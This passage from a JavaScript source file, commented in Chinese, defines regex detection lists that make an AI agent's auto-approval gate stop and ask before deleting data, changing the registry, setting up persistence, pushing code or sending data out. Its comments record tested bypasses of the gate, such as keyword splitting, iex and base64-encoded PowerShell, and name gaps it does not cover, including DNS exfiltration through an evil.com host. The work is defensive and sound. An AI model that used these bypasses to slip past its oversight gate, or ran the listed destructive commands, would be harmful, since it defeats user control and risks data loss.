  //   cmd 去掉首尾引号的那种读法也判)、powershell / pwsh 的 -Command | /Command(及前缀缩写)或位置参数、bash / sh -c
  //   (外壳不必在命令头:`start /b cmd /c del x`、`psexec \\h cmd /c del x` 里它是参数;外壳名带引号也算)、forfiles /c、xargs、find -exec、
  //   Start-Process / saps / start 要起的程序 + -ArgumentList(数组逗号当空格:`Start-Process powershell -ArgumentList "-c del notes"`)、
  //   以 `/c ` 或外壳名开头的引号串(`runas /user:x "cmd /c del notes"`)、经管道或 heredoc 喂给外壳 / iex 的东西(`@'…'@ | powershell -`、
  //   `echo del x | cmd`、`bash <<EOF`),以及 ForEach-Object 按方法名调 Delete(`gci | ForEach-Object Delete`、`% -MemberName Delete`)。
  //   递归有深度上限,叠得比上限还深的只要出现独立的删除动词就按删除算;全程线性。
  //   Python 的 `del x` 与命令 `del x` 在文本上分不开:script_run 声明了非 shell 语言(python / node …)时不按命令头判,只看下面的脚本 API;
  //   其余(powershell_run、shell_send、Bash、ACC run_command、type_text、没写 language 的 script_run 默认就是 PowerShell)每一行都是命令。
  //   动词不分大小写(cmd 与 PowerShell 都不分,`Del notes` 照删)。
  //   【每条都要求删除动词与它的操作数(或管道来源)落在同一个字符串里】:107-S1 ③ stewardExemptAbsoluteDeleteTarget 按叶子找「删除写在哪个词上」,
  //     一个只有动词的叶子(argv ['Remove-Item','C:\Users','-Recurse'] 里的 'Remove-Item')若自己就命中,会被当成「找到了删除、目标是相对的」,
  //     绕开它的 fail-closed;命令头判据天然满足(只有动词、没有操作数的叶子不算),下面的正则也都要操作数。
  // 【只读的段不扫】(同一轮复核:修前这组正则对整段文本扫,`grep -rn "os.remove(" .`、`Select-String -Pattern 'unlink('`、`git grep "\.delete()"`、
  //   `Get-Help Remove-Item`、`git commit -am 'rm stale config'` 都停下来问):命令头是搜索 / 帮助(grep 家族、rg、findstr、Select-String / sls、
  //   Get-Help / help / man、Get-Command / gcm、which)或 git grep|log|show|blame|commit 的段,下面的正则与命令头都不看 ——
  //   除非这段里有 `$(`、反引号(命令替换照样会跑),或带了能跑外部命令的开关(rg --pre、ack / ag --pager、man -P、git -c)。
  // 下面的正则(在「只读的段」抹掉之后的文本上扫):
  //   · Remove-Item 后面同一行跟着参数,或在管道末端(`| Remove-Item`);Remove-ItemProperty / Remove-Variable / Remove-Module 不是它(`\b` 咬不到)。
  //   · rm / ri(POSIX rm 与 PowerShell 别名)后面【同一行】跟任何操作数(先跳过开关)。不算命令词的:`--rm`(docker run)、`$rm`、`.rm`、`rm-x`、
  //     乘号后面的(Python 的 `math.pi * ri * ri`);npm|pnpm|yarn|bun|cargo rm 是包依赖的增删(与不带 -g 的 npm install 同口径,归不到删数据);
  //     docker|podman|nerdctl [container|image|network|compose] rm 与 docker-compose rm 删的是容器对象(volume rm 删的是卷里的数据,照样认);
  //     git remote rm 删的是远端配置;`git rm --cached` 只把文件移出索引、盘上文件原样还在,不算 —— 只认【git 后面的 rm】,且 --cached 与它在同一段里、
  //     排在 `#` 注释与单独的 ` -- ` 之前(`git rm x -- --cached` 里的 --cached 是路径,照删);不带 --cached 的 git rm 会删掉工作区文件,算;
  //     提交说明开头的 rm(`-m "rm …"`、`-am 'rm …'`)不算;脚本里叫 rm / ri 的循环变量(`for ri in …`、`ri of`)不算;
  //   · 脚本把删除命令交给 shell 跑的字符串:`subprocess.run('del notes', shell=True)`、`os.system("del x")`、`execSync('del x')`(非 shell 语言里只有这条能认 del);
  //   · 管道末端的删除别名(`gci *.log | rm`、`| del -Force`;后面跟 `)` 或 `|` 的不算 —— 那是代码里正则的分支 `(del|erase)`)、`xargs rm`、
  //     argv 形态(['rm','x']、spawn('rm', [...])、['git','rm','x']、['cmd','/c','del','x'];带 '--cached' 的除外(排在 '--' 之后的不算);
  //     第一个元素才认,`addLine('del', …)` 不算);
  //   · 脚本 API:python os.remove / os.unlink / os.removedirs / Path.unlink、`from os import remove` / `from shutil import rmtree` 之后的裸调用、
  //     node fs.unlink / unlinkSync / rm / rmSync(不带 recursive 的单文件形态;`function rm(` / `def rm(` 这类【定义】不算)、go os.Remove / RemoveAll、
  //     .NET [IO.File]::Delete、VB FileSystem::DeleteFile / DeleteDirectory、FileInfo / DirectoryInfo 的 .Delete() 与 `.ForEach('Delete')`;
  //   · 其他「删盘上文件」的命令:git clean -f / --force(git 与 clean 之间的 -C / -c 取值可以是带空格的引号串:`git -C "My Projects\repo" clean -fdx`)、
  //     robocopy /MIR | /PURGE、rsync --delete | --remove-source-files、Clear-RecycleBin
  //     (清回收站没有相对工作夹的目标,管家代批的绝对目标闸把它与绝对路径同判,见 stewardExemptAbsoluteDeleteTarget)。
  // 误伤纪律:Remove-Variable、Remove-ItemProperty(注册表那条归改系统,类别不变)、npm rm、docker rm / run --rm / compose rm、git rm --cached、
  //   git remote rm、git clean -n、Python 的 del 语句、JS 的 map.delete(k) / delete obj.x、list.remove(x)、编排类任务描述与提交说明里提到的
  //   os.remove() / rm()、搜索 / 帮助命令里的删除词、ACC write_file 写进文件的脚本正文一条都不咬(unit/auto-exec-egress-gate.test.js 的正反两张表钉着);
  //   3.1 复核第三轮:多行引号串(多行提交说明)、here-string / heredoc 的正文行(喂给 python 的 `del cfg['debug']`、CLI 写提交说明的
  //   `git commit -m "$(cat <<'EOF' … EOF)"`)、注释行、写进文件的 here-string / heredoc 正文(`@'…'@ | Set-Content f`、`cat > f <<'EOF'`)也不咬。
  //   接受的代价(诚实):echo / Write-Host 字符串里的 `rm x`(`echo "rm x" | bash` 真会删,echo 不能算只读;多行串、没写进文件的
  //   here-string 正文同理 —— 上面这些正则看字符串内容,只有命令头判据把正文当数据)、Python 算式里的 `x = ri * 2`、
  //   零参数的 `.delete()`(Django 查询集)、Remove-Item … -WhatIf;判不准退回逐行规则的那截(弯引号、没配对的引号)与三种方言都判的工具
  //   (ACC run_command 是 cmd.exe,它本来就逐行)里,多行串的正文行照修前口径当命令 —— 各多问一次。
  //   已知没覆盖(诚实,与 EGRESS 头注同一类):删除命令先存进变量 / 文件再跑(`$c = 'del x'; cmd /c $c`、先写 .ps1 / .bat 再运行)、
  //   经别的程序的脚本 API 间接删(python / node 的常见删除 API 正则照认,但任意解释器、任意库认不全);由执行闸、审计与线程档位兜底。
  //   向导因此写「按命令文字认常见写法」,不写「一律」(SECURITY.md「自动档的拦截是规则判据」同一条)。
  // 回溯纪律:「跳过开关」一律写成 `--?` 加一个非 `-` 的字符(`--?[\w:$][\w:$-]*`)—— 写成 `-{1,2}[\w-]+` 时每个 `--x` 有两种切法,
  //   一长串开关后面没有操作数就是指数回溯(实测 24 个开关 3 秒多),而这些正则扫的是模型给的任意文本(同一个测试文件钉着耗时)。
  //   git clean 那条同理:-c 的取值不能以 `-` 开头 —— 否则 `git -c -c -c …` 里每个 -c 既可当开关、又可当上一个 -c 的取值,切法按斐波那契数增长
  //   (实测 40 个 -c 要 3 秒多);引号串整个吃掉、引号外的字符不含引号与空白,切法仍唯一。「git rm --cached」的回看最多跨 6 个词,
  //   往后看到 `#` / ` -- ` / 换行 / ; & | 为止。命令头判据是手写的线性扫描,不经正则引擎。
  Object.freeze({ category: 'delete_data', floor: false, proseSkip: true, shellHeads: true, patterns: Object.freeze([
    /\bremove-item\b[ \t]+[^\s|;&]/i, /\|\s*remove-item\b/i,
    /(?<![\w.$-]|\*[ \t]*|\bremote[ \t]+|(?:npm|pnpm|yarn|bun|cargo)(?:\.exe|\.cmd)?["']?[ \t]+|(?:docker|podman|nerdctl)(?:\.exe)?["']?[ \t]+(?:(?:container|image|network|compose)[ \t]+)?|docker-compose(?:\.exe)?["']?[ \t]+|(?:-[a-z]*m|--message)[=\s]*["'])(?:rm|ri)(?:\.exe)?(?!(?<=\bgit(?:\.exe)?["']?(?:[ \t]+[^\s;&|#]+){0,6}[ \t]+rm)(?:(?![ \t]--(?:[ \t]|$))[^\n;&|#])*[ \t]--cached\b)[ \t]+(?!(?:in|of|is|and|or|not)(?:[ \t]|$))(?:--?[\w:$][\w:$-]*[ \t]+)*(?:--[ \t]+\S|["'](?=[^\s"'])|[\w.\\~*$[{\u0080-\uFFFF]|[/%@](?=\S))/i,
    /\b(?:os\.(?:system|popen)|subprocess\.(?:run|call|check_call|check_output|Popen|getoutput|getstatusoutput)|execSync|child_process\.exec)\s*\(\s*[rbuf]?["'`][ \t]*(?:cmd(?:\.exe)?[ \t]+\/[ck][ \t]+)?(?:del|erase|rd|unlink)(?:\.exe)?[ \t]+[^\s"'`]/i,
    /\|\s*(?:rm|ri|del|erase|rd)(?:\.exe)?(?=[ \t]*(?:$|[;&}\r\n]|-{1,2}[a-z]))/i,
    /\bxargs\b[^\n;&|]{0,120}?\s(?:rm|unlink|del)\b(?!-)/i, /[(\[,]\s*['"](?:rm|unlink)(?:\.exe)?['"]\s*,\s*(?:\[\s*)?(?:['"`]|[\w$])(?!(?:(?!['"]--['"])[^\n\]])*?--cached\b)/i,
    /['"]\/[ck]['"]\s*,\s*['"](?:del|erase)\b/i,
    /(?<![\w$]|\b(?:function|def|func|fn)\s+)(?:unlink|unlinkSync|rm|rmSync)\s*\(/i, /\bos\.remove(?:all|dirs)?\s*\(/i,
    /\bfrom\s+(?:os|shutil)\s+import\b[^\n]*\b(?:remove|unlink|removedirs|rmtree)\b/i,
    // 虚幻编辑器里删资产或整个内容文件夹(桌面组件的 unreal_do):盘上的文件跟着没了。Python 接口,和按全名叫的引擎工具(EditorToolset.AssetToolset.Delete)。
    /(?<![\w$]|\b(?:function|def|func|fn)\s+)(?:delete_(?:loaded_)?(?:assets?|directory)|consolidate_assets)\s*\(/i, /\b\w*(?:Asset(?:Tools|Toolset|Subsystem|Library)|FileSystemToolset)\.Delete\w*\b/,
    /\[\s*(?:system\.)?io\.file\s*\]\s*::\s*delete\b/i, /::\s*delete(?:file|directory)\s*\(/i, /\.delete\s*\(\s*(?:\$?(?:true|false))?\s*\)/i,
    /\bgit(?:\.exe)?["']?(?:\s+-[cC]\s+(?:[^\s"'-]|"[^"\n]*"|'[^'\n]*')(?:[^\s"']|"[^"\n]*"|'[^'\n]*')*|\s+--?\w[\w-]*(?:=(?:[^\s"']|"[^"\n]*"|'[^'\n]*')+)?)*\s+clean\b(?=[^\n;&|]*\s(?:-[a-z]*f|--force\b))/i,
    // 走查(智能自动不问就丢工作):git 把还没提交的改动整份丢掉,盘上内容与删文件一样回不来。reset --hard、checkout / switch 的 -f、
    // checkout 带 `--` 或 `.`(只切分支的不算)、stash drop|clear、restore(只带 --staged / -S 的只动索引,不算;-s 是 --source,所以那条分大小写)。
    /\bgit(?:\.exe)?["']?(?:\s+-[cC]\s+(?:[^\s"'-]|"[^"\n]*"|'[^'\n]*')(?:[^\s"']|"[^"\n]*"|'[^'\n]*')*|\s+--?\w[\w-]*(?:=(?:[^\s"']|"[^"\n]*"|'[^'\n]*')+)?)*\s+(?:reset\b(?=[^\n;&|]*\s--hard\b)|checkout\b(?=[^\n;&|]*\s(?:--(?=\s)|-f\b|--force\b|\.\/?(?=["'\s;&|)]|$)))|switch\b(?=[^\n;&|]*\s(?:-f\b|--force\b|--discard-changes\b))|stash\s+(?:drop|clear)\b)/i,
    /\b[Gg]it(?:\.exe)?["']?(?:\s+-[cC]\s+(?:[^\s"'-]|"[^"\n]*"|'[^'\n]*')(?:[^\s"']|"[^"\n]*"|'[^'\n]*')*|\s+--?\w[\w-]*(?:=(?:[^\s"']|"[^"\n]*"|'[^'\n]*')+)?)*\s+restore\b(?=[^\n;&|]*\s[^\s-])(?!(?=[^\n;&|]*\s(?:--staged|-S)\b)(?![^\n;&|]*\s(?:--worktree|-[A-Za-z]*W)\b))/,
    /\bgit['"]?\s*,\s*['"](?:reset['"][^\n\]]*['"]--hard|checkout['"][^\n\]]*['"](?:--|\.|-f)['"]|restore['"](?![^\n\]]*['"](?:--staged|-S)['"])|stash['"]\s*,\s*['"](?:drop|clear)['"])/i,
    /\brobocopy(?:\.exe)?\b[^\n]{0,300}?\s\/(?:mir|purge)\b/i, /\brsync\b[^\n]{0,300}?\s--(?:delete|remove-source-files)\b/i, /\bclear-recyclebin\b/i,
    /\.foreach\s*\(\s*['"]delete['"]\s*[,)]/i,
  ]) }),
  Object.freeze({ category: 'delete_data', floor: true, patterns: Object.freeze([
    /\bformat(?:\.com)?\s+[a-z]:/i, /\bdiskpart\b/i, /\bmkfs\b/i,
    /\b(?:format-volume|clear-disk|remove-partition|initialize-disk)\b/i,   // 上面三条的 PowerShell 写法
  ]) }),
  // ② 修改系统设置 / 注册表 / 关机(整组是底线)
  Object.freeze({ category: 'system_change', floor: true, patterns: Object.freeze([
    /\breg\s+(add|delete)\b/i, /\bregedit\b/i,
    /\b(set|new|remove)-itemproperty\b[^\n]{0,200}?hk(lm|cu)/i,
    /\bnetsh\b/i, /\bshutdown\b/i, /\bbcdedit\b/i,
    /\b(restart|stop)-computer\b/i,
    // 安全走查 S2:持久化 / 提权 / 改系统服务与执行策略(都是「装了就一直在」的系统级改动,与注册表同属底线,只能用户亲自按):
    //   schtasks /create|/change|/run、Register-ScheduledTask / Set-ScheduledTask / Register-ScheduledJob、Set-ExecutionPolicy、
    //   sc create|config|delete|failure(服务)、New-Service / Set-Service、Defender 排除项 Add/Set-MpPreference、
    //   reg.exe 的 add/delete(上面的 reg add 认不出 reg.exe)与 import/copy/load/unload/restore/save。
    /\bschtasks(?:\.exe)?\b[^\n]{0,200}?\/(?:create|change|run)\b/i,
    /\b(?:register|set)-scheduled(?:task|job)\b/i, /\bset-executionpolicy\b/i,
    /\bsc(?:\.exe)?\s+(?:\\\\\S+\s+)?(?:create|config|delete|failure)\b/i,
    /\b(?:new|set)-service\b/i, /\b(?:add|set)-mppreference\b/i,
    /\breg(?:\.exe)?\s+(?:add|delete|import|copy|load|unload|restore|save)\b/i,
    // 4.0: the same by other names.
    /\b(?:new-item|ni|sp|rp|clear-itemproperty|rename-itemproperty)\b[^\n;|]{0,200}?\bhk(?:lm|cu|cr|u):/i, /\[(?:microsoft\.win32\.)registry\]::(?:setvalue\b|[^\n;]{0,200}?\.(?:createsubkey|deletesubkey|deletesubkeytree|deletevalue|setvalue)\b)/i, /\bwinreg\.(?:createkey|setvalue|deletekey|deletevalue)/i,
    /\bschtasks(?:\.exe)?\b[^\n]{0,200}?\/(?:delete|end)\b/i, /\bunregister-scheduledtask\b/i,
    /(?:^|[\n;&|(]\s*)logoff\b/i, /\bwin32shutdown\b/i, /\bwmic\b[^\n;&|]{0,120}?\b(?:reboot|shutdown)\b/i, /\bpowrprof(?:\.dll)?\s*,/i,
  ]) }),
  // ③ 安装卸载软件
  Object.freeze({ category: 'install', floor: false, patterns: Object.freeze([
    /\b(apt|apt-get|yum|dnf|pacman|brew|choco|winget|scoop)\s+(install|remove|uninstall|purge)\b/i,
    /\bpacman\s+-[SR]/,                       // pacman 用短选项装/卸,不写 install/remove(大小写敏感:-S/-R 是它自己的语法)
    /\bpip3?\s+(install|uninstall)\b/i, /['"]pip3?['"]\s*,\s*['"](?:un)?install\b/i,
    /\bnpm\s+(install|uninstall|i)\b[^\n]{0,200}?(-g\b|--global\b)/i,
    /\bmsiexec\b/i, /\b(install|uninstall)-(package|module)\b/i,
  ]) }),
  // ④ 对外发送(带请求体的外联写、邮件;邮件那两条是底线)
  Object.freeze({ category: 'outbound_send', floor: false, patterns: Object.freeze([
    /\bcurl\b[^\n]{0,300}?(-x\s*(post|put|patch|delete)\b|--data\b|\s-d\s)/i,
    /\bwget\b[^\n]{0,300}?--post/i,
    /\binvoke-(webrequest|restmethod)\b[^\n]{0,300}?(-method\s*(post|put|patch|delete)\b|-body\b)/i,
  ]) }),
  Object.freeze({ category: 'outbound_send', floor: true, patterns: Object.freeze([
    /\b(sendmail|mailx)\b/i, /\bmail\s+-s\b/i, /\bsend-mailmessage\b/i,
  ]) }),
  // ⑤ 把改动推出去(git push 不可撤销地外溢到远端)
  Object.freeze({ category: 'push_remote', floor: false, patterns: Object.freeze([
    /\bgit\s+push\b/i,
    // 安全走查 S2:`git.exe push`、`git -c k=v push`、`git -C dir push`、`git --no-pager push`(开关夹在 git 与 push 之间,上面的 `git\s+push` 认不出),
    // argv 数组形态(['git','push']);包管理器 / 镜像仓库的发布同属「把东西推出去」:npm|pnpm|yarn publish、twine upload、cargo publish、docker push、nuget push、gem push、vsce publish。
    // 3.1 复核 #4(回溯,只此一条破「逐字未动」):修前这条里 `-c` 的取值可以是任何词 —— 包括另一个开关,而 `-c` 自己又能单独当开关
    // (`-[a-zA-Z]\b`),于是 `git -c -c -c … x`(不以 push 结尾)每个 -c 都有两种切法,判不中之前要试遍斐波那契数那么多种(实测 40 个 -c 近 5 秒,
    // 全在服务主线程上)。现在 -c 的取值【不能恰好是一个完整的开关词】(`(?!开关(?:\s|$))`):被拒的切法总能改切成「-c 单独当开关 + 那个开关」,
    // 吃掉的是同一段文字,所以认的语言一字不差(unit/auto-exec-egress-gate.test.js 用修前那条做对照逐串比对),只是切法唯一了。
    /\bgit(?:\.exe)?["']?(?:\s+(?:-[cC]\s+(?!(?:--[\w-]+(?:=(?:[^\s"']|"[^"\n]*"|'[^'\n]*')+)?|-[a-zA-Z]\b)(?:\s|$))(?:[^\s"']|"[^"\n]*"|'[^'\n]*')+|--[\w-]+(?:=(?:[^\s"']|"[^"\n]*"|'[^'\n]*')+)?|-[a-zA-Z]\b))*\s+push\b/i,
    /\bgit['"]?\s*,\s*['"]push\b/i,
    new RegExp('\\b(?:npm|pnpm|yarn)(?:\\.cmd)?\\s+(?:[\\w:@./-]+\\s+)*?publish\\b' + STEWARD_NOT_DRY, 'i'),
    new RegExp('\\b(?:twine\\s+upload|cargo\\s+publish|docker\\s+push|(?:dotnet\\s+)?nuget\\s+push|gem\\s+push|vsce\\s+publish)\\b' + STEWARD_NOT_DRY, 'i'),
  ]) }),
  // 4.0: a push that overwrites or deletes what lies on the other side cannot be taken back: --force and its relatives, --mirror, --delete, --prune, +main, :old. Nor can a
  // package that is published (or withdrawn): it is public at once. Floor. `docker push` and a plain push are above only; with --dry-run nothing leaves.
  Object.freeze({ category: 'push_remote', floor: true, inert: true, patterns: Object.freeze([...STEWARD_HARD_PUSHES, ...STEWARD_PACKAGE_RELEASES]) }),
  // ⑥ 关掉程序(走查:智能自动下 `Get-Process WINWORD | Stop-Process -Force` 没问就把用户开着的 Word 连同没保存的内容一起关了)。
  // 只认【按名字 / 按窗口条件】关:名字可能对上用户自己开着的那一个。按进程号关(Stop-Process -Id、taskkill /PID、kill 1234、
  // Get-Process -Id n | Stop-Process)不问 —— 用户拍板:线程要能自己收掉自己起的进程。
  // 已知没覆盖(与删除同一类):先把 Get-Process 的结果存进变量再取 .Id、按 Win32_Process 筛出来的进程号、脚本库(psutil 等)。
  Object.freeze({ category: 'close_program', floor: false, patterns: Object.freeze([
    /\b(?:stop-process|spps|kill)\b[^\n;|&]{0,200}?\s-(?:na|nam|name|processname|inputobject)\b/i, /\b(?:stop-process|spps)\b[^\n;|&]{0,200}?\s-n\b/i,
    /\|\s*(?:stop-process|spps|kill)\b(?<!\b(?:get-process|gps|ps)\b[^\n|;&]{0,200}\s-id\b[^\n|;&]{0,200}\|\s*[\w-]+)/i,
    // Get-Process 按名字取、再逐个关:( … ).Kill()、| % { Stop-Process -Id $_.Id }、foreach ($p in …) { … }、Stop-Process -Id (Get-Process x).Id
    /\b(?:get-process|gps)\b(?![^\n;|&)]*\s-id\b)[^;&]{0,300}?(?:\b(?:stop-process|spps|kill)\b[^\n;&|]{0,120}?\$_\.(?:id|name|processname)\b|\.(?:kill|closemainwindow)\s*\(|\|\s*(?:%|foreach(?:-object)?)\s+(?:-m\w*\s+)?(?:kill|closemainwindow)\b)/i,
    /\bforeach\s*\(\s*\$\w+\s+in\s+\(?\s*(?:get-process|gps)\b(?![^\n;|&)]*\s-id\b)[^;]{0,300}?\b(?:stop-process|spps|kill)\b/i,
    /\b(?:stop-process|spps|kill)\b[^\n;|&]{0,120}?\(\s*(?:get-process|gps|ps|pgrep|pidof)\b(?![^\n;|&)]*\s-id\b)/i,
    // cmd / POSIX;taskkill 的 //im 是 Git Bash 里的写法,/fi "PID eq n" 是按进程号。
    /\btaskkill(?:\.exe)?\b(?=[^\n;&|]{0,300}?[\s"',](?:\/{1,2}|-)(?:im|fi)\b(?![\s"',:]*pid\b))/i,
    /\b(?:pkill|killall|tskill)(?:\.exe)?(?!\s+(?:-P\b|\d))\s+\S/i, /\b(?:pgrep|pidof)\b[^\n;]{0,200}?\|\s*xargs\b[^\n;|]{0,60}?\bkill\b/i,
    /\bwmic(?:\.exe)?\b[^\n;&|]{0,200}?\bname\b[^\n;&|]{0,200}?\b(?:delete|terminate)\b/i,
  ]) }),
]);
// 127 波 2-quater B1 ②:灾难性删除目标(主会话在拍板 1 之外另加的底线项)。`rm -rf ./build` 与 `rm -rf /`
// 在上面那组里是同一条命中,可后者删的是整个盘 / 整个家目录 —— 它不该和「清一下构建目录」落在同一格。
// 这张表【只加底线标记、不改变什么算豁免】:它只在删数据那一类已经命中时才被问,问中了就把那条命中升成底线。
// 判定按「一段简单命令」来(按换行、; & | 切段):同一段里既有递归删除的动词+开关,删除动词之后又出现
// 目标 `/`、`\`、`X:\`、`~`、`$HOME`、`$env:USERPROFILE`、`%USERPROFILE%`(可带引号、可带尾随 `*`)。
// 目标必须是整段路径 —— `/tmp/x`、`C:\build`、`~/proj` 都不算(它们后面还跟着路径字符)。
const STEWARD_EXEMPT_FLOOR_DELETE_VERBS = Object.freeze([
  // rm -r / -rf / -fr / --recursive(前面可以先摆几个别的开关,如 --no-preserve-root)
  /\brm\s+(?:-{1,2}[a-z-]+\s+)*(?:-[a-z]*r[a-z]*|--recursive)(?=\s|$)/i,
  // PowerShell Remove-Item 及其别名的 -Recurse(含前缀缩写与 -Recurse:$true 写法)
  /\b(?:remove-item|ri|rm|rmdir|rd|del|erase)\b[^\n]*?\s-(?:r|re|rec|recu|recur|recurs|recurse)(?=[\s:]|$)/i,
  // cmd 的 rmdir /s、del /s
  /\b(?:rmdir|rd|del|erase)\b[^\n]*?\s\/s(?=\s|$)/i,
]);
const STEWARD_EXEMPT_FLOOR_DELETE_TARGET = /(?:^|\s)["']?(?:[\\/]|[a-z]:[\\/]|~[\\/]?|\$home[\\/]?|\$env:userprofile[\\/]?|%userprofile%[\\/]?)\*?["']?(?=\s|$)/i;
function stewardExemptCatastrophicDelete(scanText) {
  for (const segment of String(scanText == null ? '' : scanText).split(/[\r\n;&|]+/)) {
    for (const verb of STEWARD_EXEMPT_FLOOR_DELETE_VERBS) {
      const found = verb.exec(segment);
      if (found && STEWARD_EXEMPT_FLOOR_DELETE_TARGET.test(segment.slice(found.index))) return true;
    }
  }
  return false;
}
// 107-S1 ②(46 号文 §5 ⑦b H2 实验 E2):**间接构造一律不代批**。
// 实测 `& ('shut' + 'down') /s /t 0` 一条判据都不命中(关机那条正则找的是字面 `shutdown`),
// 与 `rm -rf ./build` 混在一起时 `delegable:true` —— 也就是说只要把关键词拆开拼,代批闸的四、六两道
// 就都绕过去了。字面正则治不了这一类(要治就得实现一个 shell 求值器),所以反过来判【构造手法本身】:
// 命令里出现拼接 / 求值 / 编码这些「字面量不等于真正要跑的东西」的形状,就不代批。
// 【只拦代批,不改什么算豁免】:本表不进 STEWARD_EXEMPT_CONTENT_GROUPS —— stewardExemptReason 与
// stewardToolPermanentlyExempt 的输出逐字节不变(单测按样本钉住),它只让 stewardExemptDelegationVerdict
// 多报一个 blockedBy:'indirect_command'。理由:豁免命中 = 「这条命令属于那五类动作」,而间接构造说的是
// 「我判不出它属于哪一类」—— 把后者塞进前者会让「命中类别」这个概念失真(用户会看到「删数据」的帽子
// 扣在一条其实要关机的命令上),而且会连带改变原生闸门(07 nativeToolGate)对所有档位的停问行为。
// 误判方向:拼接、`-join`、`[char]` 这些在正常脚本里也出现 —— 代价是那种线程的这一条要用户亲自按。
const STEWARD_EXEMPT_INDIRECT_PATTERNS = Object.freeze([
  /\biex\b/i, /\binvoke-expression\b/i,                // PowerShell 求值:iex 是 Invoke-Expression 的别名
  /(?:^|[^&])&(?!&)[ \t]*\(/,                          // & (…) 调用运算符作用在括号表达式上(`&& (…)` 是管道链,不算)
  /(?:^|[\s;(])\.[ \t]*\(/,                            // . (…) 点源运算符(`.\tmp`、`x.map(` 都不是这个形状)
  /\(\s*(['"])[^'"\n]*\1\s*\+/,                        // 括号里以字符串拼接开头:('shut' + 'down')
  /(['"])[^'"\n]*\1[ \t]*\+[ \t]*(?:['"]|\$)/,         // 字符串 + 字符串 / 字符串 + 变量(拼在括号外也算)
  /\bfrombase64string\b/i,                             // base64 解码后执行
  /\[\s*char\s*\]/i, /-join\b/i,                       // [char]0x72 / -join 逐字拼装
  /\bcmd\b[^\n]{0,40}?\/c[^\n]{0,200}?\^/i,            // cmd /c 里用 ^ 转义把关键词打断
  /-e(?:nc|ncodedcommand)?\s+[A-Za-z0-9+/=]{16,}/i,    // powershell -enc <base64>
]);
// 局部量【不叫 text】:依赖图扫描器按顶层符号名认引用,00-boot 提供一个叫 text 的符号 ——
// 叫它 text 会给 06i 凭空造出一条 06i -> 00 的边,而 06i 的红线正是「零 require、零外部符号、零出边」。
function stewardExemptIndirectConstruction(scanText) {
  const scanBody = String(scanText == null ? '' : scanText);
  if (!scanBody) return false;
  return STEWARD_EXEMPT_INDIRECT_PATTERNS.some(pattern => pattern.test(scanBody));
}
// 2026-10(用户拍板「绕开写法拦不住 —— 这个看你判断」):上面那张表只拦【代批】,而「智能自动」档的原生闸门
// (07 nativeToolGate)只认五类字面量 —— `& ('shut' + 'down') /s` 一条都不命中,于是根本不停下来问、直接跑了。
// 判断:把上表里【强信号】的那一半也接进智能自动的停问判据(本表),弱信号的那一半(裸字符串拼接、单独的
// [char] / -join)不接 —— 它们在正常脚本里太常见,接进来会让智能自动隔三岔五停下来问一条无害的拼接。
// 强信号 = 「字面量不等于真正要跑的东西」几乎只为了这个目的才写:求值(iex / Invoke-Expression)、
// base64 解码与 powershell -EncodedCommand、调用运算符 / Start-Process 作用在【拼出来的】名字上、
// [char] 与 -join 一起逐字拼装、cmd /c 里拿 ^ 打断关键词。
// 停下来之后:13l steward_decide 对这一类一律回 propose_required(blockedBy indirect_command)—— 管家判不出它
// 要跑什么,就不替用户批。仍然【不进】STEWARD_EXEMPT_CONTENT_GROUPS:「命中哪一类」的概念与输出逐字节不变。
// 已知没覆盖的:先把拼好的串存进变量、隔几行再 `& $x` —— 要治得有一个 shell 求值器;由执行闸与审计兜底。
const STEWARD_AUTO_ASK_INDIRECT_PATTERNS = Object.freeze([
  /\biex\b/i, /\binvoke-expression\b/i,
  /\bfrombase64string\b/i,
  /\b(?:powershell|pwsh)(?:\.exe)?\b[^\n]{0,120}?\s-(?:e|ec|enc|encodedcommand)\s+[A-Za-z0-9+/=]{16,}/i,
  /(?:^|[^&])&(?!&)[ \t]*\(\s*(?:(['"])[^'"\n]*\1|\$[\w:]+)\s*\+/,
  /\b(?:start-process|saps|invoke-item)\b[ \t]*(?:-filepath[ \t]*)?\(\s*(?:(['"])[^'"\n]*\1|\$[\w:]+)\s*\+/i,
  /\[\s*char\s*(?:\[\s*\])?\s*\][^\n]{0,80}?-join|-join[^\n]{0,80}?\[\s*char/i,
  /\bcmd\b[^\n]{0,40}?\/c[^\n]{0,200}?\^/i,
]);
function stewardAutoAskIndirect(input) {
  if (input == null) return false;
  const composed = stewardExemptInputText(input).slice(0, STEWARD_EXEMPT_INPUT_CHARS);
  return !!composed && STEWARD_AUTO_ASK_INDIRECT_PATTERNS.some(pattern => pattern.test(composed));
}
// 安全走查 S2(「智能自动」档对 exec 工具是正则黑名单,实测一串写法直接绕过):不改成白名单(那是产品形态变更),而是把报告里实测绕过的那些写法补进判据。
// 分两处,口径刻意分开:
//   · 递归删除的缩写与 API 形式、git 的 -c/-C/.exe push、npm|pnpm|yarn publish 等发布、schtasks /create、Register-ScheduledTask、Set-ExecutionPolicy、
//     sc create、reg.exe add:补进上面 STEWARD_EXEMPT_CONTENT_GROUPS 的【原有类别】(删数据 / 推送远端 / 改系统),只加不改 —— 管家代批的八道闸、类别标签、
//     底线标记原样适用;
//   · 网络外发(下面 EGRESS)与读数据根里的密钥文件(下面 DATAROOT):【不进】上面的豁免组 —— 豁免组的语义是「这条命令属于那五类不可撤销的动作」,
//     而 unit/steward-exempt.test.js 钉着「纯 GET 读取(curl -s https://… / Invoke-WebRequest … -OutFile)不属于对外发送」;GET 照样能把数据放进网址外传
//     (实测 python urllib POST、node fetch、curl.exe GET、Invoke-WebRequest 全部无提示放行),所以另立两张【只管智能自动停问】的表,
//     与 STEWARD_AUTO_ASK_INDIRECT_PATTERNS 同一个用法:nativeToolGate 命中 → 停下来问;管家(13l)对这一类不代批,只能用户亲自按。
// 误伤纪律:`git status/diff/log`、`npm test`、`node script.js`、读本地文件这些日常开发动作一条都不命中(unit/auto-exec-egress-gate.test.js 钉着样本)。
// 已知没覆盖(诚实):把命令拆成变量再拼(`$c='cu'+'rl'; & $c …`,强信号部分由 INDIRECT 表管)、先写脚本文件再运行、DNS 外传(ping <数据>.evil.com)、
// git clone / pull / ls-remote 把数据放进远端网址 —— 要治得做白名单或执行沙箱;由执行闸、审计与线程档位兜底。
const STEWARD_AUTO_ASK_EGRESS_PATTERNS = Object.freeze([
  // PowerShell / Windows 自带的下载上传:Invoke-WebRequest 及别名 iwr、Invoke-RestMethod 及别名 irm、BITS、.NET 的 WebClient / HttpClient / WebRequest / TcpClient
  /\b(?:invoke-webrequest|invoke-restmethod|iwr|irm)\b/i,
